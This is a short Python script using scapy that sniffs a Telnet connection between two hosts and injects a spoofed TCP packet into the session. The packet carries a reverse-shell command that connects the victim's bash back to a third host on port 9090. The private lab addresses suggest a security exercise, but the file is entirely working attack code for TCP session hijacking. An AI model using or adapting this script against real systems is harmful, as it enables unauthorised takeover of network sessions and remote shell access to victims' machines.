#!/usr/bin/python3
from scapy.all import *


def spoof(pkt):
    old_ip = pkt[IP]
    old_tcp = pkt[TCP]

    newseq = old_tcp.seq + 10  # intentionally add a bit more (data will be buffer)
    newack = old_tcp.ack + 1
    ip = IP(src="10.0.2.6", dst="10.0.2.7")
    tcp = TCP(sport=old_tcp.sport, dport=23, flags="A", seq=newseq, ack=newack)
    data = "\n/bin/bash -i > /dev/tcp/10.0.2.8/9090 0<&1 2>&1\n"
    pkt = ip / tcp / data
    ls(pkt)
    send(pkt, verbose=0)
    quit()


myFilter = "tcp and src host 10.0.2.6 and dst host 10.0.2.7" + " and dst port 23"
sniff(filter=myFilter, prn=spoof)
